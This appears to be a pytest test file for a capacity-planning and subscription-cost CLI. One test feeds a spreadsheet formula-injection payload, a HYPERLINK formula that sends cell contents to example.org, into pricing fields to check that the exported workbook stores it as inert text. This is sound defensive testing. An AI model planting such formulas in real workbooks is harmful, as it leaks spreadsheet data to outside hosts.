import json
import os
import re
import shutil
import subprocess

import openpyxl
import pytest

from corepair.cli import main
from corepair.config import load_pricing

PRICING = """
currency: EUR
discount_rate_pct: 7.5
models:
  core_pair: {unit: core_pair, list_price: 1000}
terms:
  1y: {years: 1, discount_pct: 19, annual_list_growth_pct: 5, renewal_discount_pct: 12}
  2y: {years: 2, discount_pct: 21, annual_list_growth_pct: 5, renewal_discount_pct: 10}
  3y: {years: 3, discount_pct: 25.6, annual_list_growth_pct: 4}
  3p: {years: 3, discount_pct: 27, prepaid: true}
"""
PLAN = """
node_shape: {vcpu: 8, memory_gib: 64}
waves:
  - name: one
    applications:
      - {name: a, replicas: 10, cpu_m: 1000, memory_mib: 4096, cpu_usage_m: 100, memory_usage_mib: 1024}
  - name: two | three
    applications:
      - {name: b, replicas: 10, cpu_m: 2000, memory_mib: 4096}
"""
WORKER = {"name": "w1", "vcpu": 6, "memory_gib": 32, "labels": {}, "taints": []}


@pytest.fixture
def run(tmp_path, capsys, monkeypatch):
    monkeypatch.chdir(tmp_path)
    monkeypatch.delenv("PROM_TOKEN", raising=False)
    (tmp_path / "pricing.yaml").write_text(PRICING)
    (tmp_path / "plan.yaml").write_text(PLAN)
    (tmp_path / "s.json").write_text(json.dumps({"nodes": [WORKER], "workloads": [
        {"name": "run", "namespace": "x", "replicas": 1, "cpu_request_m": 64000, "mem_request_mib": 1},
        {"name": "etcd", "namespace": "kube-system", "replicas": 1, "cpu_request_m": 64000}]}))

    def call(*args):
        code = main([str(a) for a in args])
        out, err = capsys.readouterr()
        return code, out, err
    call.path = tmp_path
    return call


def ok(result):
    code, out, err = result
    assert code == 0, err
    return out


def failed(result, message):
    code, out, err = result
    assert (code, out) == (2, ""), out + err
    assert message in err and len(err.splitlines()) == 1


def test_measure_json_is_only_json(run):
    code, out, err = run("measure", "--snapshot-in", "s.json", "--json")
    assert code == 0 and "loaded snapshot" in err
    doc = json.loads(out)
    assert doc["cpu_usage_vcpu"] is None and doc["measured_workloads"] == 0


def test_measure_does_not_invent_usage(run):
    out = ok(run("measure", "--snapshot-in", "s.json"))
    assert "CPU used (p95): not measured" in out
    assert "nobody consumes" not in out


def test_measure_rejects_options_that_would_be_ignored(run):
    failed(run("measure", "--snapshot-in", "s.json", "--snapshot-out", "b.json"), "cannot be combined")


def test_audit(run):
    code, out, _ = run("audit", "--snapshot-in", "s.json", "--fail-on-findings")
    assert code == 1 and "w1: 6 vCPU -> 2 core-pairs" in out
    (run.path / "empty.json").write_text('{"nodes": [], "workloads": []}')
    failed(run("audit", "--snapshot-in", "empty.json"), "no nodes")


def totals_of(out):
    return [int(line.split("|")[-2]) for line in out.splitlines() if line.startswith("| ") and "Through" not in line]


def test_plan_shape_overrides_are_independent(run):
    assert "8 vCPU / 64 GiB" in ok(run("plan", "--plan", "plan.yaml"))
    assert "16 vCPU / 64 GiB" in ok(run("plan", "--plan", "plan.yaml", "--node-vcpu", 16))
    assert "8 vCPU / 128 GiB" in ok(run("plan", "--plan", "plan.yaml", "--node-memory-gib", 128))


def test_plan_uses_requests_where_usage_is_missing(run):
    out = ok(run("plan", "--plan", "plan.yaml", "--basis", "usage"))
    assert "| 21.0 |" in out   # 1 measured + 20 requested
    assert "1 of 2 workloads have no measured usage" in out


def test_plan_starts_from_a_snapshot(run):
    base = totals_of(ok(run("plan", "--plan", "plan.yaml")))
    code, out, err = run("plan", "--plan", "plan.yaml", "--snapshot-in", "s.json")
    assert code == 0 and "1 in kube and openshift namespaces" in err
    more = totals_of(out)
    assert len(more) == 3 and more[-1] > base[-1]
    assert "| (running now) | 1 | 64.0 |" in out
    failed(run("plan", "--plan", "plan.yaml", "--snapshot-in", "gone.json"), "gone.json")


def test_plan_counts_bare_metal_units(run):
    args = ("plan", "--plan", "plan.yaml", "--node-vcpu", 256, "--ha-spare", 0, "--unit", "bare_metal")
    assert totals_of(ok(run(*args))) == [1, 2]
    assert totals_of(ok(run(*args, "--max-cores-per-unit", 64))) == [2, 4]


@pytest.mark.parametrize("old, new, message", [
    ("name: two | three", "name: one", "two waves are named"),
    ("cpu_m: 2000", "cpu: 2000", "unknown fields: cpu"),
    ("cpu_m: 2000, ", "", "cpu_m is empty"),
    ("replicas: 10, cpu_m: 2000", "replicas: x, cpu_m: 2000", "not a number"),
    ("waves:", "waves: 3\nx:", "not a list"),
    (PLAN, "waves:\n  - name: one\n    applications:\n", "no applications"),
    (PLAN, "waves:\n", "no applications"),
    (PLAN, "a: [", "not valid YAML"),
])
def test_plan_errors(run, old, new, message):
    assert old in PLAN
    (run.path / "plan.yaml").write_text(PLAN.replace(old, new))
    failed(run("plan", "--plan", "plan.yaml"), message)


@pytest.mark.parametrize("old, new, message", [
    ("discount_pct: 19", "discount_pct: REPLACE_ME", "terms.1y.discount_pct"),
    ("list_price: 1000", "list_price: '1,000'", "models.core_pair.list_price"),
    ("list_price: 1000", "list_price: .nan", "models.core_pair.list_price"),
    ("years: 1", "years: 0", "terms.1y.years"),
    ("prepaid: true", "prepaid: later", "terms.3p.prepaid"),
    ("discount_pct: 19", "discount: 19", "unknown fields: discount"),
])
def test_pricing_errors(run, old, new, message):
    (run.path / "pricing.yaml").write_text(PRICING.replace(old, new))
    failed(run("cost", "--pricing", "pricing.yaml", "--units", 1), message)


def test_example_pricing_is_refused():
    example = os.path.join(os.path.dirname(__file__), "..", "examples", "pricing.example.yaml")
    with pytest.raises(ValueError, match="placeholder"):
        load_pricing(example)


def test_cost_limits(run):
    cost = ("cost", "--pricing", "pricing.yaml", "--units", 32)
    failed(run(*cost, "--base-units", 40), "more than --units")
    failed(run(*cost, "--base-units", 8, "--growth-start-year", 4), "after the horizon")
    failed(run(*cost, "--model", "none"), "unknown subscription model")
    for bad in (("--growth-start-year", 0), ("--horizon", 0), ("--base-units", 0)):
        with pytest.raises(SystemExit) as e:
            run(*cost, *bad)
        assert e.value.code == 2
    out = ok(run(*cost, "--sensitivity", 10, 8))
    assert "NPV @ 7.5%" in out
    assert re.findall(r"^\| (\d+) \|", out, re.M) == ["8", "9", "10"]


def test_cost_without_a_saving(run):
    out = ok(run("cost", "--pricing", "pricing.yaml", "--units", 1, "--short-term", "3y", "--long-term", "2y"))
    assert "saves nothing" in out and "| n/a |" in out


def test_workbook_text_is_not_a_formula(run):
    formula = '=HYPERLINK("https://example.org/?"&B8,"x")'
    (run.path / "pricing.yaml").write_text(
        PRICING.replace("list_price: 1000", "list_price: 1000, sku: '" + formula + "'")
        .replace("currency: EUR", 'currency: "=1+1\\x07"').replace("  1y:", '  "=2+2":'))
    ok(run("cost", "--pricing", "pricing.yaml", "--units", 1, "--short-term", "=2+2", "--xlsx", "c.xlsx"))
    book = openpyxl.load_workbook(run.path / "c.xlsx")
    texts = [c for ws in book for row in ws for c in row if str(c.value).startswith(("=H", "=1+1", "=2+2"))]
    assert len(texts) >= 8 and all(c.data_type == "s" for c in texts)
    assert book["Scenarios"]["B4"].data_type == "f"


@pytest.mark.skipif(not shutil.which("soffice"), reason="needs LibreOffice to calculate the workbook")
@pytest.mark.parametrize("short, long, horizon", [("1y", "3y", 5), ("2y", "3p", 5), ("1y", "2y", 3)])
def test_workbook_agrees_with_the_command_line(run, short, long, horizon):
    out = ok(run("cost", "--pricing", "pricing.yaml", "--units", 7, "--short-term", short,
                 "--long-term", long, "--horizon", horizon, "--xlsx", "c.xlsx"))
    subprocess.run(["soffice", f"-env:UserInstallation=file://{run.path}/profile", "--headless",
                    "--convert-to", "xlsx:Calc MS Excel 2007 XML", "--outdir", "calc", "c.xlsx"],
                   check=True, capture_output=True, timeout=120)
    sheet = openpyxl.load_workbook(run.path / "calc" / "c.xlsx", data_only=True)["Scenarios"]
    rows = [[c.strip() for c in line.split("|")] for line in out.splitlines() if line.startswith("| All")]
    total = 4 + horizon
    for row, column in zip(rows, "CE"):
        assert f"{sheet[f'{column}{total}'].value:,.0f}" == row[3]
        assert f"{sheet[f'{column}{total + 1}'].value:,.0f}" == row[4]
